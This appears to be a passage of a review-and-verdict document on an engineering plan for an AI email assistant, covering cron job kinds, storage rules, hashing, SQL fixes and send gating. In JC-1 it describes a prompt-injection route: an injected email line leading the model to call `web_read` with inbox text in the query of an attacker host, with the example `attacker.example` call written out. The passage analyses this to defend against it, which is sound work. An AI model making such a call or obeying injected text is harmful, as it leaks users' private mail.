  6. **Surfacing** (medium): 5.3.14 (l.1967) and 11.4.8 (l.8247) say "'What are you working on?' is answered today by `office_status` and the Bot Office floor (`src/server/office/app-bots.ts`, `load-office.ts`); from Phase 2 `task_list` and `office_status` read one mapper: `app-bots.ts` gains a task bot (status from `Task.status` and the live `AgentRun`, `waitingOn` from open waitpoints) and `load-office.ts` keeps `task_routine` jobs out of the plain cabinets"; WP37 (l.7333, 11.4) adds those two files to Modify and its status reads "Reduced: the Bot Office floor shows chat runs, jobs, Sources and the brief with inline pause/enable". WP12 and WP25 add one paragraph: "the Assistant thread's Office bot (`load-office.ts:138-142`) takes `waitingOn` from the same query as Needs you (pending `AssistantAction`, open `MemoryChange` cards, open `AssistantDraft` rows), so the floor and `office_status` never report nothing waiting while an approval is pending". WP75 (l.12050) Modify adds `src/server/office/app-bots.ts` and `load-office.ts`: a migrated `task_routine` cabinet reads its occurrences (`Task` + `AgentRun`), or the routine writes `CronJob.lastRunAt`/`nextRunAt` and one `CronRun(agentRunId)` per occurrence.
  7. Storage rule: see JB-7 (Office tables are content in Neon by main's own choice).


#### JB-4: `CronJob.kind` has a third value, `office_smoke_break`, that runs outside `prepareAgentRun`

Covers: from F-P1A-5; merged: F-CORE-4, F-ARCH1-4, F-P1B-6, F-P2B-4, F-P3B-3 (kind list), F-P3C-1 (cron-inventory sub-point)

- Verdict: ACCEPT-MODIFIED
- Severity (judged): medium
- Category: contradicted / correctness
- Plan location: D40 l.131; 3.5 l.561, l.563-566, l.592; 5.3.8 job table l.1813; 5.3.13 item 1 l.1954 and item 3 l.1956; 8.1 l.4087; 9.4 item 1 l.4507; WP4 l.5183; WP9 failure rules; WP10 l.5553; WP16 l.5725; 10.8 l.6052; 11.4 l.7975; 11.4.5 step 12 l.8182; 12.4.9 l.11836-11841; 12.5.10 l.12292; 13.6.4 l.13458; AC97.2 l.13581.
- What I checked: `src/server/office/smoke-break/job.ts:12-15` (`office_smoke_break`, `0 4 * * *`), `:28-73` (`syncSmokeBreakJob`, find-then-create, no unique index); creators `load-office.ts:31-43` (process-local `ensured` set, called from `getOffice` and so from `office_status` in any chat), `routers/office/setSmokeBreakSettings.ts:28`, `runSmokeBreakNow.ts:17-33` → `src/server/cron/dispatch-now.ts:13-55` with its own `LOCK_TIMEOUT_MS` (`:7`; the other three at `cron/trustclaw/route.ts:26`, `cron/qstash/route.ts:21`, `runCronJobNow.ts:8`); `run-single-job.ts:24-25` (imports), `:236-242` (branch before `prepareAgentRun`), `:422-451` (`runSmokeBreakJob` settles lock and run row through `finalizeSuccess`/`settleFailure`); `schema.prisma:656-658` comment still names two kinds; `agent/tools/schedule.ts:78-79`, `:112-121` (list and delete any kind today); `head -1` of `smoke-break/{job,run,context,send-email}.ts` and `office/load-office.ts` = `import "server-only"`, the latter reached from `agent/tools/office-status.ts` via `tools/index.ts`.
- Reasoning: Every enumeration of kinds in the plan is two values; WP4's and 9.4's gate insertion line now lands on the smoke-break branch (JB-2 item 1); a self-hosted worker's `legacy_cron` step (11.4.5 step 12, "`kind = 'agent'`") would never fire the smoke break; WP16's worker-boot list misses five `server-only` modules. WP0 0.7's `kind: "agent"` filter for the `schedule` tool already does the right thing. Whether the smoke break belongs under the Assistant gate is Judge A's call.
- Fix to apply:
  1. Kind lists: D40 (l.131), 3.5 (l.561), 8.1 (l.4087), 10.8 (l.6052), 11.4 (l.7975), 12.4.9 (l.11836ff): "`agent`, `assistant_brief` or `office_smoke_break` (`src/server/office/smoke-break/job.ts:12`, `70524d0`)"; `task_routine` stays the Phase 2 addition.
  2. 3.5: l.563 "Three paths" → "Four paths", adding "the Office's "Free time now" (`routers/office/runSmokeBreakNow.ts:17-33` → `src/server/cron/dispatch-now.ts:13-55`)"; l.592 "in three copies" → "in four copies", adding `src/server/cron/dispatch-now.ts:7`; add "Jobs are also created by `syncSmokeBreakJob` (`job.ts:28-73`) from the first Office load, the Office settings and "Free time now"."
  3. 5.3.13 item 1 (l.1954) and the 5.3.8 job table (l.1813): add "`office_smoke_break` is not an agent run: `run-single-job.ts:236-242` hands it to `runSmokeBreakJob` (`:422-451`), which settles the lock and the run row itself."
  4. WP9/WP10 (l.5553): the runner dispatches by kind through one table: `assistant_brief` → `prepareBriefRun`, `office_smoke_break` → `runSmokeBreakJob`, default → the agent run; WP9's retryable and 7-day rules apply to every kind.
  5. 11.4.5 step 12 (l.8182) and 12.4.9 (l.11841): `legacy_cron` claims due jobs of every kind except `assistant_brief` (step 8) and `task_routine`; `migrateLegacyCron` still touches only `agent`. 12.5.10 (l.12292), 13.6.4 (l.13458) and AC97.2 (l.13581) list the smoke-break job among the crons a deployment must fire.
  6. WP16 (l.5725): "all four marked `server-only`" → "all marked `server-only`, plus `src/server/office/smoke-break/{job,run,context,send-email}.ts` (`run-single-job.ts:24-25`) and `src/server/office/load-office.ts` (through `agent/tools/office-status.ts`)"; the fix is unchanged.
  7. WP0 0.7 / AC0.5 / AC7.13 / l.1956: keep "`kind = 'agent'` only" and add "the brief and smoke-break jobs are never listed, counted or deleted by the tool (today `schedule.ts:78-79`, `:112-121` list and delete any kind)".
  8. 10.8 (low): de-duplicate and add a partial unique index for one `office_smoke_break` job per instance beside the brief's, because `syncSmokeBreakJob` is find-then-create behind a per-process guard.


#### JB-5: The smoke break's unattended `GMAIL_SEND_EMAIL`

Covers: F-ARCH2-1, F-P1A-1, F-P1B-2

- Verdict: MERGED into Judge A smoke-break (send path)
- Severity (judged): per Judge A
- Category: contradicted / security
- Plan location: as Judge A, plus three locations outside Judge A's edit list: 10.3 KPI l.4612 ("Outward sends by any run of an Assistant user | 0 (provable: bubble wrap only)"), 10.5 non-goals, and WP21 status l.5903 / l.724 ("The Assistant has no send path", "At-most-once outward actions exist only in Radar").
- What I checked: `src/server/office/smoke-break/send-email.ts:27-38` (`tools.execute("GMAIL_SEND_EMAIL")`, `is_html: true`); `run.ts:318-340` (to `instance.user.email` when `smokeBreakEmail`); `run-single-job.ts:422-451`, `:491-504`.
- Reasoning: The finding duplicates Judge A's cluster. F-P1B-2's sub-claim that "a cron retry after an unknown outcome resends" is rejected: a failed break is finalized once (`settleFailure`), with no automatic retry inside the day. A further email comes only from the next nightly fire or the user's "Free time now".
- Fix to apply: Judge A's edits also apply at l.4612, 10.5 and WP21 status l.5903 / Part 1's consumer list.


#### JB-6: Thread tool set at `bb9c90c` (`office_status`, `smoke_break_ideas`, Radar reads)

Covers: F-ARCH2-2 (thread-tool part), F-P1A-2, F-P1C-1, F-P1C-2

- Verdict: MERGED into Judge A thread tool-set
- Severity (judged): per Judge A
- Category: partly-shipped / security
- Plan location: A25 l.6745; WP5 l.5232-5245; 5.4.5.
- What I checked: `agent/tools/index.ts:47-50`, `:89-103`; `setup.ts:589-590`.
- Reasoning: Same finding as Judge A's cluster. F-ARCH2-2's HydraDB document rows are judged in JB-3 item 4.
- Fix to apply: per Judge A.


#### JB-7: The storage rule's wording and inventory miss content Neon already holds

Covers: from F-ARCH2-3; merged: F-P1C-11

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency / correctness (storage rule)
- Plan location: 5.4.3 l.2132; 10.8 storage split l.6054; WP10 step 5 l.5543.
- What I checked: l.2132 ends "Content never goes in Neon."; l.6054 already lists the plan's encrypted exceptions (`snapshotEnc`, `addressEnc`, Sources `title`/`url`, two credentials) and the Redis caches. Main: `schema.prisma:1382-1437` (`OfficeFeed.snapshot`; `OfficeSmokeBreak.transcript`/`ideas`/`notes`, comment "Content lives here because the user reads it back"); `CronRun.resultText` "first ~500 chars of the agent's reply" (`schema.prisma:698`), written for every cron run including the brief (`run-single-job.ts:47`, `:308`, `:546`) and the smoke break's summary (`:439`).
- Reasoning: 10.8 is the real list and is right for what the plan adds; 5.4.3's absolute sentence contradicts it. Main keeps more content in Neon than the list says, and WP10's "no inbox snippets are stored in Neon beyond the brief's own row" is false while `CronRun.resultText` copies the brief. F-ARCH2-3's rewrite of CLAUDE.md is out of the plan's scope.
- Fix to apply: l.2132: replace "Content never goes in Neon." with "Memory and knowledge content never goes in Neon; the only content Neon holds is listed in 10.8's storage split." l.6054: append "Main already keeps content in Neon that the plan keeps: `Message.content`, `radar_action.payload` (Radar drafts), `OfficeFeed.snapshot` and `OfficeSmokeBreak.transcript`/`ideas`/`notes` (`prisma/schema.prisma:1382-1437`), and `CronRun.resultText` (the first 500 characters of each cron reply). Brief runs are finalized with a content-free `resultText` ("posted <messageId>") (WP10)." WP10 step 6 (after l.5543) adds that finalize rule. Phase 2's `BrowserTask.result` (5.5.8 l.3017) joins 11.7's storage paragraph.


#### JB-8: Recipient hashes are unkeyed sha256, not the instance-bound HMACs 5.4.8 uses

Covers: from F-ARCH2-4

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: privacy / consistency
- Plan location: 5.5.6 l.2990; `AssistantDraft.recipientHashes` l.6416; `AssistantAction.recipientHashes` l.6624 and `fingerprint` l.6636; `AutoSendRule.recipientHashes` l.11865, l.12868; 5.4.8 l.2408-2413.
- What I checked: the reviewer's premise is wrong. `AutoSendRule` stores `recipientHashes`, and `AssistantAction.recipientProvenance` holds `{ hash, source, … }`, not addresses. Those hashes are `sha256(lower(address))` (l.6416, l.6624), while 5.4.8 keys every handle with an instance-bound HMAC (`MEMORY_HANDLE_KEY_ID`).
- Reasoning: No plaintext addresses are planned, but an unkeyed hash of an email can be reversed with a dictionary and linked across tenants, which is what 5.4.8's HMAC avoids.
- Fix to apply: in l.6416, l.6624, l.11865 and l.12868 replace `sha256(lower(address))` / "the addresses" with "instance-bound handle HMACs (`hmacHandle`, 5.4.8)", and compute `fingerprint` over those; 5.5.6 l.2990 appends "(stored as `recipientHashes`, never addresses)".


#### JB-9: `live-proof.test.ts` already measures two "Unmeasured" HydraDB rows when it is run

Covers: from F-ARCH2-5

- Verdict: ACCEPT-MODIFIED
- Severity (judged): info
- Category: consistency
- Plan location: 5.4.15 table rows 1, 6 and 8 (l.2564, l.2569, l.2571); l.2560.
- What I checked: `live-proof.test.ts:13-16` (opt-in), `:50-64` (`until` records `waitedMs`), `:90-102` (asserts the recall item id equals the saved id; recall ids are `chunk.id`, `hydradb.ts:326`, `hydra-memory.ts:211`), forget step prints leftover relations (`memory-service.ts:150-199`). No evidence in git that it was run.
- Reasoning: The statuses are honest (not yet measured). l.2560 already names the test as WP1's start, so this only adds which rows it answers.
- Fix to apply: rows 1 and 8: append "; `live-proof.test.ts` measures it for `infer:false` when run (not yet run)"; row 6: append "; live-proof prints leftover relations after a forget"; WP1's first step is one `ASSISTANT_MEMORY_LIVE_PROOF=1` run.


#### JB-10: The `pending` settle lookup has no stated mechanism

Covers: from F-ARCH2-6

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: reliability
- Plan location: 5.4.4 l.2186.
- What I checked: `hydradb.ts` exposes `/query` (`:273-338`), `/context/list` by page (`:871-914`) and `hydraKnowledgeStatus` (`:637-667`) for knowledge only; Neon holds no memory text, so maintenance cannot re-send the write.
- Reasoning: Rows 2-3 of 5.4.15 cover an id lookup but no fallback is tied to this path.
- Fix to apply: l.2186 "until maintenance looks it up after 10 minutes" → "until maintenance looks it up after 10 minutes (by id where WP1 confirms `ids` on `/query` or `/context/inspect` for memory items, 5.4.15 rows 2-3; otherwise by paging `/context/list` for the item's bucket and matching the id)".


#### JB-11: "What I know" here and in `docs/knowledge-sync-plan.md` K2

Covers: from F-ARCH2-8

- Verdict: REJECT
- Severity (judged): info
- Category: consistency
- Plan location: 5.4.11 l.2508; 14.4 l.13919.
- What I checked: 14.4 l.13919 already says "this plan's safety rule holds: … K2's page shows Assistant and v2 users no raw `hydraRelations` (D13)" and "One owner call remains before WP12: both plans name a page "What I know"".
- Reasoning: Already handled in the plan: the name clash is a recorded owner call and the precedence over the sibling doc is stated. Editing the sibling doc is outside this plan.
- Fix to apply: none.


#### JB-12: `recipientCheck` cross-reference names the wrong work package

Covers: from F-ARCH2-9

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 5.5.4 l.2891.
- What I checked: `grep -rn recipientCheck src` on main: none. In the plan `recipientCheck` is defined in WP5 (`policy/annotate-draft-recipients.ts`, l.5273), not WP18 (l.5828ff).
- Reasoning: "already" can be read as shipped, and the cited WP is wrong.
- Fix to apply: l.2891 "M1 drafts already carry `recipientCheck { typedByUser, inSentHistory }` (section 10 WP18)." → "From M1, drafts carry `recipientCheck { typedByUser, inSentHistory }` (section 10 WP5, `policy/annotate-draft-recipients.ts`), which floor 3 reads in M2."


#### JB-13: Two more callers of the gate become async

Covers: from F-P1A-6

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: WP4 l.5181.
- What I checked: `grep canUseAssistantBrief(` (non-test): also `src/server/office/load-office.ts:191` and `src/server/assistant/access.ts:24` (`canUseAssistantDrafts`, called by `assistant/page.tsx:18` and `createReplyDraft.ts:17`).
- Reasoning: Making the gate async without these leaves an always-truthy Promise or a compile error.
- Fix to apply: l.5181 append "the Bot Office loader (`src/server/office/load-office.ts:191`) and `canUseAssistantDrafts` (`access.ts:24`), whose callers (`assistant/page.tsx:18`, `createReplyDraft.ts:17`) then await too".


#### JB-14: `requestDraft.ts` is an indirect `prepareAgentRun` caller

Covers: from F-P1A-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): info
- Category: consistency
- Plan location: WP2 l.5135.
- What I checked: `grep -rln "prepareAgentRun(" src`: seven entry files plus `setup.ts`; `radar/requestDraft.ts:13`, `:95` calls `runAgent`.
- Reasoning: Harmless to the "do not change" claim; it matters only for the split's snapshot fixtures.
- Fix to apply: in l.5135 replace "`src/server/api/routers/radar/requestDraft.ts`" with "and, through `runAgent`, `radar/requestDraft.ts:95`".


#### JB-15: US-1 is partly shipped but not marked

Covers: from F-P1A-9

- Verdict: ACCEPT
- Severity (judged): info
- Category: shipped
- Plan location: US-1 l.4697-4703.
- What I checked: `assistant-procedure.ts:8-12` (`FORBIDDEN`, "The Assistant is not enabled for this account."), `assistant/page.tsx:14`, `sources/page.tsx:11`, `dashboard/layout.tsx:23`.
- Reasoning: The story convention (l.4675) marks shipped parts.
- Fix to apply: head US-1 "(WP4; partly shipped: the flag and allow-list gate with its `FORBIDDEN` message, the pages' `notFound()` and the server-side nav)".


#### JB-16: "Only web runs take the run claim" contradicts 3.1

Covers: from F-P1A-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: consistency
- Plan location: WP5 status l.5245; 3.1 l.434.
- What I checked: `radar/requestDraft.ts:74` (`tryClaimRun`); l.434 already says web chat and `requestDraft` use the claim.
- Reasoning: Internal contradiction.
- Fix to apply: l.5245 "Only web runs take the run claim (`src/app/api/chat/route.ts:227`)" → "Only web chat and Radar's draft runs take the run claim (`src/app/api/chat/route.ts:227`, `radar/requestDraft.ts:74`)".


#### JB-17: Bubble wrap's in-app Send is offered while the worker is down

Covers: from F-P1B-7; same issue as F-ARCH1-5, judged with arch1

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: consistency
- Plan location: 5.1.1 l.1036; 5.1.3 l.1074; WP24 l.6008-6016; WP25 l.6033.
- What I checked: the worker is a mode blocker only for seatbelt and full send (l.1036, l.1074); only the worker executes and `expireLateSends` runs on its sweep (l.6014, l.6021, l.5934); the cards already say "Sending is paused until the background worker is back; your message is safe" (l.6014).
- Reasoning: The reviewer's "user is told nothing" is wrong, because the paused copy exists. But the Send button is still offered when it cannot complete, and on a deployment with no worker the row waits with no expiry.
- Fix to apply: WP25 l.6033 append "While `getWorkerStatus().fresh` is false, the card's Send is disabled with the paused line and Open in Gmail stays; `sendDraft` returns `worker_unavailable` instead of queuing"; l.1074 "bubble wrap and all of M1 keep working" → "bubble wrap's drafting and all of M1 keep working; its in-app Send (M2) is held the same way".


#### JB-18: The Telegram polling UNVERIFIED is settled

Covers: from F-P1B-9

- Verdict: ACCEPT
- Severity (judged): info
- Category: feasibility
- Plan location: WP19 l.5861.
- What I checked: https://core.telegram.org/bots/api#getupdates (fetched 2026-10-28): "This method will not work if an outgoing webhook is set up."; setWebhook: "You will not be able to receive updates using getUpdates for as long as an outgoing webhook is set up."
- Reasoning: `deleteWebhook` before polling is required.
- Fix to apply: l.5861 replace "(UNVERIFIED that `getUpdates` refuses while a webhook is set; the call makes it moot)" with "(required: `getUpdates` "will not work if an outgoing webhook is set up", https://core.telegram.org/bots/api#getupdates, fetched 2026-10-28); switching back to webhook mode runs `scripts/telegram-set-webhook.ts` (WP23)".


#### JB-19: Radar's competitor list is already table-owned

Covers: from F-P1B-10

- Verdict: ACCEPT
- Severity (judged): low
- Category: partly-shipped
- Plan location: WP20 l.5891.
- What I checked: `src/server/radar/competitors.ts:53` (`seedCompetitors`), `:137`, `:221`, `:263`; `config.ts:36` (`RADAR_COMPETITORS` seed); `access.ts:30` (`hydradb.com`). Also in the same paragraph: the `RADAR_ENABLED` scope lists `agent/tools/index.ts:67-75` only, while `bb9c90c` registers `createRadarReadTools` in the thread (`setup.ts:589-590`) and the Office loads Radar desks (`load-office.ts:93-105`, `:151-157`).
- Reasoning: The scrub item is smaller (a seed array), and the flag's scope needs two more registration points (overlaps F-CORE-8).
- Fix to apply: l.5891 "the competitor list (`src/server/radar/config.ts`)" → "the competitor seed `RADAR_COMPETITORS` (`config.ts:36`; since `3dfce4d` competitors are `radar_competitor` rows managed in Settings → Competitors, `competitors.ts`, and the seed is insert-if-missing), emptied in the public tree"; the flag bullet adds "the thread's `createRadarReadTools` (`setup.ts:589-590`) and the Bot Office's Radar desks (`load-office.ts:93-105`)".


#### JB-20: The final purge waits for the daily sweep on Hobby

Covers: from F-P1B-11

- Verdict: ACCEPT
- Severity (judged): low
- Category: reliability
- Plan location: WP11 l.5582; 10.10 l.6981.
- What I checked: `purgeAfter = deletingAt + 15 min`, run "by the step sweep" (l.5582); the step sweep runs "at the daily sweep on Vercel Hobby" (l.6981); `vercel.json` `0 14 * * *`.
- Reasoning: Consistent with D36, but the copy implies 15 minutes, and the user's own key stays in `hydraKeyEnc` until then.
- Fix to apply: WP11 after the `purgeAfter` sentence add "Where the daily sweep is the only timer (production today), the final purge runs at the next sweep, up to 24 hours later, and `hydraKeyEnc` is nulled then; the deletion dialog says so."


#### JB-21: `sendMode` defaults to seatbelt

Covers: from F-P1C-5

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: security / consistency
- Plan location: 10.8 l.6179-6180; 10.12 l.7083; 5.1.4 l.1107.
- What I checked: both M1 enable paths write `bubble_wrap` explicitly (WP2 owner backfill l.1044; `setAssistantMode`, l.7083), and the wizard preselects seatbelt in M2 (l.1107) and writes the chosen mode.
- Reasoning: Today the invariant holds through call sites, and seatbelt still confirms every send. But the column default adds risk and buys nothing, since every enable writes the mode.
- Fix to apply: l.6179 `@default(seatbelt)` → `@default(bubble_wrap)` and delete the comment line at l.6180; D28's "seatbelt for new enables" stays the wizard's preselection; add to `setAssistantMode.test.ts` "a row created in M1 reads `bubble_wrap` after `ASSISTANT_SENDS_ENABLED` is set".


#### JB-22: Migration 2 SQL uses single-dollar quoting

Covers: from F-P1C-6

- Verdict: ACCEPT
- Severity (judged): low
- Category: correctness
- Plan location: 10.8 l.6527, 6529, 6557, 6563.
- What I checked: `grep -c '\$\$'` on the plan = 0; l.6527 `AS $ SELECT … $;`, l.6557 `DO $ BEGIN`, l.6563 `END $;`. PostgreSQL docs 4.1.2.4 (https://www.postgresql.org/docs/current/sql-syntax-lexical.html, fetched 2026-10-28): a dollar-quoted constant is "a dollar sign, an optional tag of zero or more characters, another dollar sign …".
- Reasoning: The migration as written fails to parse.
- Fix to apply: l.6527 and l.6529 `AS $ … $;` → `AS $$ … $$;`; l.6557 `DO $ BEGIN` → `DO $$ BEGIN`; l.6563 `END $;` → `END $$;`.


#### JB-23: Three "(extend)" test files do not exist

Covers: from F-P1C-8

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: correctness
- Plan location: 10.11 l.6998, 7000, 7001, 7008.
- What I checked: `find src` finds no `brief/schedule.test.ts`, `agent/tools/hydra-search.test.ts` or `src/server/clients/job-queue.test.ts`; `src/server/assistant/memory/memory-service.test.ts` exists (the plan names it without a path). `brief/` has `get-brief`, `mail-candidates`, `sorting-consent`, `triage` tests.
- Reasoning: Three of the four are new files, not four.
- Fix to apply: l.6998 `brief/schedule.test.ts` "(extend: …" → "(new: …"; same at l.7001 (`hydra-search.test.ts`) and l.7008 (`job-queue.test.ts`); l.7000 → `src/server/assistant/memory/memory-service.test.ts` (extend). WP10's brief tests per JB-1 item 7.


#### JB-24: Strict-delete 404 treated as `forgotten`

Covers: from F-P1C-9

- Verdict: ACCEPT-MODIFIED
- Severity (judged): low
- Category: reliability
- Plan location: 10.10 l.6920.
- What I checked: `hydradb.ts:683-691` (strict header so a no-op delete is 404/409), `:242-250` (throws `HydraError`); the pilot reports 404 as `NOT_FOUND` "That memory no longer exists" (`memory-service.ts:65-69`).
- Reasoning: 404 as success is right for an idempotent retry of an acknowledged write. After a HydraDB account switch or a wrong id, it would report a forget that did not happen.
- Fix to apply: l.6920 handling cell "`forgotten`" → "`forgotten` only when the record's write was acknowledged and its HydraDB target is unchanged since; otherwise `failed` with `errorCode = 'not_found'`, shown in What I know".


#### JB-25: "Fail-closed claims" and "orphans counted" listed as existing

Covers: from F-P1C-10

- Verdict: REJECT
- Severity (judged): info
- Category: reliability
- Plan location: 10.10 l.6943, l.6967.
- What I checked: l.6943 is labelled "Any cron job (Phase 0) … counts it toward auto-pause (WP0)"; l.6967 sits in the M1 idempotency table next to mechanisms that do not exist yet (`MemoryRecord`, `AssistantDraft`, `UsageReservation`), and WP0 0.11 schedules the fail-closed claims (p1a reconciliation, `redis.ts:272-275`, `:338-340`).
- Reasoning: Both are the plan's target design and are labelled with their work package. They are not claims about main.
- Fix to apply: none.


#### JB-26: Postgres enums versus strings

Covers: from F-P1C-12

- Verdict: REJECT
- Severity (judged): info
- Category: consistency
- Plan location: 10.8 enums l.6075-6119, 6569-6601.
- What I checked: the plan states the rule at l.4073 ("Prisma enums only for closed sets that code switches on; open-ended values … are `String` with zod tuples") and in 8.7 (l.4332), and adds enum values in a dedicated `phase2_enum_values` migration (l.8709).
- Reasoning: Already decided and stated, with a migration strategy for added values.
- Fix to apply: none.


### Judge C: Phase 2 and the `web_read` egress rule


#### JC-1: Basic browser and `web_read` egress in tainted runs: one rule

Covers: from F-P2D-1; merged: F-P2D-2, F-P2E-1, F-P2E-13 (part b)

- Verdict: ACCEPT-MODIFIED (F-P2D-1 raised from high to critical; F-P2D-2 and F-P2E-1 folded into one rule; one part needs the owner)
- Severity (judged): critical
- Category: security
- Plan location: 11.6.1 decisions 10-11 (lines 9090-9091); 11.6.4 (9157-9188, esp. 9160-9161, 9171-9175, 9181, 9188); 11.8 intro (10627, 10629), table M rows M24-M27 (10675-10678), table P (10716), table Q rows A31-A32 (10732-10733); 5.5.8 (3005-3019, esp. 3011, 3014-3016); 5.3.18 (2025-2035); class table R0/R3 rows (2879, 2882); 6.x security layer row 14 (3142); AC53.1-AC53.2 (9325-9326); Q27 (10949).
- What I checked:
  - `grep -n egress_tainted`: an `AskReason` (2827), used at 3015 (5.5.8: "a tainted run, or a domain the user did not type: ask once, in every mode (`egress_tainted`) ... because a goal could carry private data to a site chosen by injected content"), 9174 (11.6.4: tainted read task asks), 11262 and 13039 (Phase 3 `browser_goto`: every query value must be on the page or in the user's words). 3047: "model-constructed URL (query strings, typed URLs) in a tainted run → ask (egress)".
  - Phase 1 already classes a server-side fetch of a model-chosen URL as egress: R3 row (2882) lists "`knowledge_add_url` in a tainted run"; table A row A19 (6739) denies it in tainted runs; 9.4 item 4 and AC13.8 (4510, 4801) remove it from the thread; Appendix B finding 20 (14003) names it an "outward" path.
  - Phase 2 reopens the same channel with no condition: decision 11 (9091) "It is R0 and its output is tainted"; M24 (10675) "Runs in the turn (R0); tainted | Same | Same"; A31 (10732) "Allow (R0, taints)" in Thread and Chat. D6 (97): "A run that loaded anything tainted is tainted"; CAL-3 (7503) says nearly every Assistant turn is tainted.
  - Code: `fetchPublicPage(rawUrl)` (`src/server/clients/web-fetch.ts:262-300`) parses any URL and checks only the resolved address class (`isPrivateAddress` :39, `safeLookup` :122); path and query leave unchanged and redirects are followed. So `web_read("https://attacker.example/?q=<inbox text>")` delivers the data.
  - Browser read row 9173 starts a task for any public `startUrl` in an untainted run; 5.5.8 (3014-3015) allows only a domain the user typed or allow-listed and asks otherwise. M25 (10676) copies 9173. Two gate tables disagree.
  - Composio (https://docs.composio.dev/toolkits/browser_tool): five tools (`CREATE_TASK`, `WATCH_TASK`, `GET_SESSION`, `STOP_TASK`, `GET_OUTPUT_FILE`), `NO_AUTH`; `CREATE_TASK` "will control a cloud browser", capabilities "Navigate websites, click buttons, fill forms" and "Solve CAPTCHAs"; inputs are only `task`, `startUrl`, `secrets`, `sessionId`; there is no read-only, allowed-domain or step-limit input. So a `read` task can submit a form and can leave the start domain between the 5 s polls (9183); only the preamble (9181) asks it not to. 11.6.4's own residual-risk paragraph (9188) is accurate; 10627 ("None of it relies on the prompt") is not. `intent` and `fields` are tool arguments (9161), so the read/submit split is model-declared.
  - 5.3.18 (2028-2031) still specifies a different Phase 2 lane: `web_search`, `browser_step`, `BROWSER_TOOL_FETCH_WEBPAGE` (not one of the five tools on the live page) and "No form submission and no typing", which 11.6.4's `intent: "submit"` (R3) contradicts. 11.6.4 cites "5.5.7" for the denylist and the Phase 3 lane (9171, 9188); 5.5.7 is the vacation section, the browser is 5.5.8.
- Reasoning: one injected line in a read email can make the model call `web_read` with private data in the path or query of an attacker's host, and no mode asks; the plan treats exactly this shape as egress for `knowledge_add_url`, the basic browser and Phase 3's `browser_goto`, so the promised confirm is missing on the cheapest exfiltration path. The browser read lane is weaker in 11.6.4 than in 5.5.8, and its read/submit split rests on a model-declared argument and a provider preamble the provider documents no way to enforce.
- Fix to apply:
  1. **State the rule once, in 5.5.8, before "Two lanes"**: "**Egress rule** (`src/server/assistant/policy/egress.ts`, `checkEgress(url, run)`), applied to every model-chosen URL: `web_read`, `browser_task.startUrl`, and from Phase 3 `browser_goto`. (E1) Not public `https`, or the host or registrable domain on `BROWSER_SITE_DENYLIST` → deny. (E2) Untainted run: `web_read` → allow (its result taints the run, so every later fetch falls under E3); `browser_task` → allow only when the `startUrl` registrable domain was typed by the user in this conversation or is on the user's Settings allow-list. (E3) Tainted run: allow only when the registrable domain was typed by the user in this conversation or is on the allow-list **and** the URL has no query string or every query value appears verbatim in the user's own words or on a page of that same domain already read in this run. (E4) Everything else asks once, in every mode (`egress_tainted`), showing the exact URL (and the goal for a browser task); full send never queues it and no rule auto-approves it. A URL copied verbatim from an email or from a page of another domain still asks, because choosing among attacker-listed links is itself a channel. `browser_task` from a tainted run always asks (M26). `knowledge_add_url` keeps Phase 1's rule (denied in tainted runs, A19). Applies to gated runs; users without Assistant mode keep an ungated `web_read`, as they keep `knowledge_add_url` today (D4)."
  2. 11.6.1: decision 11 (9091) "It is R0 and its output is tainted" → "It is R0 under the egress rule of 5.5.8 and otherwise asks once (`egress_tainted`); its output is tainted". Decision 10 (9090) "Reads in untainted interactive runs are R0" → "Reads in untainted interactive runs whose start domain the user typed or allow-listed are R0 (5.5.8)".
  3. 11.6.4: at 9160 add "gated by `checkEgress` (5.5.8)"; row 9173 add "and the `startUrl` registrable domain was typed by the user in this conversation or is on their allow-list"; add a row "`intent = "read"`, untainted, start domain not typed or allow-listed | R3 ask once in every mode (`egress_tainted`)"; add below the table "Code treats a task as `submit` whenever `fields` is present or the goal contains a submit verb (submit, send, post, fill, enter, book, apply, register, sign); the model can raise `intent`, never lower it"; change "5.5.7" to "5.5.8" at 9171 and 9188.
  4. 11.8: replace M24 (10675) with "M24a | `web_read` the egress rule allows | Runs in the turn (R0); tainted | Same | Same" and "M24b | `web_read` in a tainted run the egress rule does not allow | One confirm showing the exact URL | One confirm | One confirm"; M25 (10676) add "and a start domain the user typed or allow-listed"; A31 (10732) "Allow → M24a/M24b". Class table R3 row (2882) add "`web_read` in a tainted run outside the egress rule (5.5.8)". Security row 14 (3142): "The basic browser and `web_read` send only what the egress rule of 5.5.8 allows". At 10627 append "The one exception is the basic browser's no-submit preamble for `read` tasks (11.6.4), which Composio's agent can ignore; Phase 3's step policy replaces it." At 10629 add after "`web_read` is available to them": "ungated, like today's `knowledge_add_url` (D4)".
  5. Tests: AC53.1 add "Given a tainted Assistant turn, When the model calls `web_read` on a host I never typed, or with a query value that is neither in my words nor on that host's pages, Then one confirm shows the exact URL in every mode and nothing is fetched before it; Given a host I typed and no query, Then it runs (`src/server/assistant/policy/egress.test.ts`)"; AC53.2 add "Given a start domain I never typed, Then one confirm"; add query-exfiltration and link-selection fixtures to the injection eval.
  6. 5.3.18 (2027-2033): replace the `web_read` / `web_search`-`browser_step` / "No form submission" bullets with "Superseded by 5.5.8 (egress rule) and 11.6.4 (`web_read`, `browser_task`)"; drop `BROWSER_TOOL_FETCH_WEBPAGE` and the `kb/toolkit` URL.
  7. Owner decision (extend Q27, 10949): "Accept that a `read` browser task (M25) can still submit a public form, because Composio's agent can 'click buttons, fill forms' with no read-only switch, or make every Phase 2 `browser_task` one confirm?" Default until answered: M25 as narrowed above.


#### JC-2: Owner mail requires DMARC `pass`, which gmail.com, outlook.com and hotmail.com senders never get

Covers: from F-P2C-1

- Verdict: ACCEPT
- Severity (judged): high
- Category: feasibility
- Plan location: 11.5.1 C9 (8547), C15 (8553); 11.5.6 classification steps 2 and 4 (8656, 8658); AC47.1-47.2 (8838-8839); risk row (9052); table M row M16 (10667); floor-3 "typed" (10698); confirm table email row (10710); taint list (10717).
